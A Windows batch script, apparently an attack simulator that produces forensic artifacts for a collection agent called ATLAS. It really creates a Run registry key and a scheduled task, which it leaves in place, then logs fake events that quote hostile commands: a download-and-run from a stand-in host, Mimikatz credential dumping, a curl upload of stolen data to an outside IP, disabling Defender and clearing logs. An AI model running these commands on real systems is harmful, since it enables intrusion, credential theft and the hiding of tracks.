@echo off
title ATLAS Advanced Attack Simulation v2 (Local Artifacts)
echo ========================================
echo   REALISTIC ATTACK SIMULATION v2
echo   Local Forensic Artifact Generation
echo ========================================
echo.

:: Ensure Administrator privileges
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo ERROR: This script must be run as Administrator.
    pause
    exit /b 1
)

set CUSTOM_SOURCE=ATLASSim
set EVENT_LOG=Application
set "WORKDIR=%TEMP%\atlas_sim_v2"

:: ── 1. Register a custom event source (once) ────────────────────────────────
echo [*] Registering event source "%CUSTOM_SOURCE%" in %EVENT_LOG% log...
powershell -Command "if (-not ([System.Diagnostics.EventLog]::SourceExists('%CUSTOM_SOURCE%'))) { New-EventLog -LogName '%EVENT_LOG%' -Source '%CUSTOM_SOURCE%' }" >nul 2>&1
if %errorlevel% neq 0 (
    echo ERROR: Could not create event source. Run as Admin and try again.
    pause
    exit /b 1
)

:: ── 2. Create actual system artifacts ───────────────────────────────────────
echo [*] Creating persistent artifacts (registry, scheduled tasks, files)...

:: Persistence: Registry Run Key
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "Updater" /t REG_SZ /d "C:\Users\jsmith\AppData\Local\svchost.exe" /f >nul 2>&1
echo       [+] Registry Run key created.

:: Persistence: Scheduled Task
schtasks /create /tn "SystemHealthCheck" /tr "mshta.exe javascript:alert('ATLAS')" /sc daily /st 09:00 /f >nul 2>&1
echo       [+] Scheduled task 'SystemHealthCheck' created.

:: Collection: Create staging area and files
mkdir "%WORKDIR%" 2>nul
echo "Normal file content" > "%WORKDIR%\normal.txt"
echo "Hidden malicious payload" > "%WORKDIR%\normal.txt:secret"
echo "Confidential Data" > "%WORKDIR%\finance_summary.xlsx"
echo "Sensitive Passwords" > "%WORKDIR%\passwords.txt"
echo       [+] ADS file and staging directory created at %WORKDIR%

:: Exfiltration: Create a mock archive
powershell -Command "Compress-Archive -Path '%WORKDIR%\*.txt', '%WORKDIR%\*.xlsx' -DestinationPath '%WORKDIR%\exfil_data.zip' -Force" >nul 2>&1
echo       [+] Mock exfiltration archive created.

echo.

:: ── 3. Write attack timeline events to the Windows Event Log ───────────────
echo [*] Writing attack phase events to %EVENT_LOG% log...
echo.

powershell -Command ^
"function LogEvt($id, $level, $msg, $raw) {"^
"  $entryType = @{'critical'='Error'; 'warning'='Warning'; 'info'='Information'}[$level];"^
"  $rawData = [System.Text.Encoding]::UTF8.GetBytes(($raw | ConvertTo-Json -Compress));"^
"  Write-EventLog -LogName '%EVENT_LOG%' -Source '%CUSTOM_SOURCE%' -EventId $id -EntryType $entryType -Message $msg -Category 0 -RawData $rawData;"^
"  Write-Host ('  + EventID: {0}  {1}' -f $id, $msg.Substring(0, [Math]::Min(70,$msg.Length)));"^
"  Start-Sleep -Milliseconds 100"^
"}"^
""^
"Write-Host '--- Phase: Initial Access ---' -ForegroundColor Cyan;"^
"LogEvt 4624 'info' 'An account was successfully logged on. Account: jsmith  Logon Type: 10  Source: 185.220.101.42' @{event_id=4624; logon_type=10; user='jsmith'; src_ip='185.220.101.42'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4776 'info' 'NTLM authentication attempted for user jsmith from 185.220.101.42' @{event_id=4776; user='jsmith'; src_ip='185.220.101.42'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4648 'warning' 'Logon using explicit credentials. Target: DC-01  Account: jsmith' @{event_id=4648; target='DC-01'; user='jsmith'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Execution ---' -ForegroundColor Cyan;"^
"LogEvt 4688 'warning' 'A new process has been created. Process: powershell.exe  CommandLine: powershell -nop -w hidden -enc JABzAD0ATgBlAHcA' @{event_id=4688; process='powershell.exe'; parent='WINWORD.EXE'; cmdline='powershell -nop -w hidden -enc JABzAD0ATgBlAHcA'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4104 'warning' 'PowerShell script block logging: Invoke-WebRequest -Uri http://evil.example.com/stage2.ps1 | IEX' @{event_id=4104; script_block='Invoke-WebRequest -Uri http://evil.example.com/stage2.ps1 | IEX'; hostname=$env:COMPUTERNAME}"^
"LogEvt 0 'warning' 'powershell: Invoke-Mimikatz -Command privilege::debug sekurlsa::logonpasswords' @{command='Invoke-Mimikatz -Command privilege::debug sekurlsa::logonpasswords'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Persistence ---' -ForegroundColor Cyan;"^
"LogEvt 1000 'critical' 'Registry run key modified: HKCU\Software\Microsoft\Windows\CurrentVersion\Run -> C:\Users\jsmith\AppData\Local\svchost.exe' @{key='HKCU\Software\Microsoft\Windows\CurrentVersion\Run'; value='C:\Users\jsmith\AppData\Local\svchost.exe'; hostname=$env:COMPUTERNAME}"^
"LogEvt 1001 'warning' 'Scheduled task created: SystemHealthCheck  Command: mshta.exe javascript:alert(1)' @{task_name='SystemHealthCheck'; command='mshta.exe javascript:alert(1)'; trigger='daily'; hostname=$env:COMPUTERNAME}"^
"LogEvt 7045 'warning' 'A new service was installed: AtlasUpdater  Path: C:\Windows\Temp\updater.exe' @{event_id=7045; service='AtlasUpdater'; path='C:\Windows\Temp\updater.exe'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Privilege Escalation ---' -ForegroundColor Cyan;"^
"LogEvt 4720 'critical' 'A user account was created: backdoor_admin  by jsmith' @{event_id=4720; new_user='backdoor_admin'; created_by='jsmith'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4728 'critical' 'A member was added to a security-enabled global group. Group: Domain Admins  Member: backdoor_admin' @{event_id=4728; group='Domain Admins'; member='backdoor_admin'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4672 'critical' 'Special privileges assigned to new logon: backdoor_admin  Privileges: SeDebugPrivilege SeLoadDriverPrivilege' @{event_id=4672; user='backdoor_admin'; privs=@('SeDebugPrivilege','SeLoadDriverPrivilege'); hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Defense Evasion ---' -ForegroundColor Cyan;"^
"LogEvt 1102 'critical' 'The audit log was cleared by backdoor_admin' @{event_id=1102; cleared_by='backdoor_admin'; hostname=$env:COMPUTERNAME}"^
"LogEvt 104 'critical' 'System log cleared by backdoor_admin' @{event_id=104; cleared_by='backdoor_admin'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4688 'critical' 'Process created: Set-MpPreference -DisableRealtimeMonitoring $true  (Windows Defender disabled)' @{event_id=4688; cmdline='Set-MpPreference -DisableRealtimeMonitoring $true'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Discovery ---' -ForegroundColor Cyan;"^
"LogEvt 0 'info' 'ARP table enumeration detected: arp -a' @{command='arp -a'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4688 'info' 'Process created: whoami /all  Parent: cmd.exe' @{event_id=4688; cmdline='whoami /all'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4688 'info' 'Process created: net user /domain  Parent: cmd.exe' @{event_id=4688; cmdline='net user /domain'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Lateral Movement ---' -ForegroundColor Cyan;"^
"LogEvt 4648 'critical' 'Explicit credential logon using psexec to FILE-SERVER-02 with hash' @{event_id=4648; tool='psexec'; target='FILE-SERVER-02'; technique='pass-the-hash'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4688 'critical' 'Process created: mimikatz.exe  (lsass credential dump)' @{event_id=4688; process='mimikatz.exe'; parent='cmd.exe'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Collection & Exfiltration ---' -ForegroundColor Cyan;"^
"LogEvt 4688 'warning' 'Process created: 7z.exe a -p infected C:\Shares\Finance\*.xlsx archive.7z' @{event_id=4688; cmdline='7z.exe a -p infected C:\Shares\Finance\*.xlsx archive.7z'; hostname=$env:COMPUTERNAME}"^
"LogEvt 4688 'critical' 'Process created: curl.exe -X POST http://185.220.101.42:8443/upload -F file=@exfil_data.zip' @{event_id=4688; cmdline='curl.exe -X POST http://185.220.101.42:8443/upload -F file=@exfil_data.zip'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '--- Phase: Cleanup ---' -ForegroundColor Cyan;"^
"LogEvt 4688 'critical' 'Process created: wevtutil cl Application  Parent: cmd.exe' @{event_id=4688; cmdline='wevtutil cl Application'; hostname=$env:COMPUTERNAME}"^
""^
"Write-Host '✅ Simulation complete. Artifacts are ready for collection.' -ForegroundColor Green"

echo.
echo ========================================
echo   ATTACK SIMULATION COMPLETED
echo   1. Registry run key modified
echo   2. Scheduled task created
echo   3. Mock exfiltration directory: %WORKDIR%
echo   4. Attack events written to Application log
echo.
echo   RUN THE ATLAS AGENT NOW TO COLLECT.
echo ========================================
pause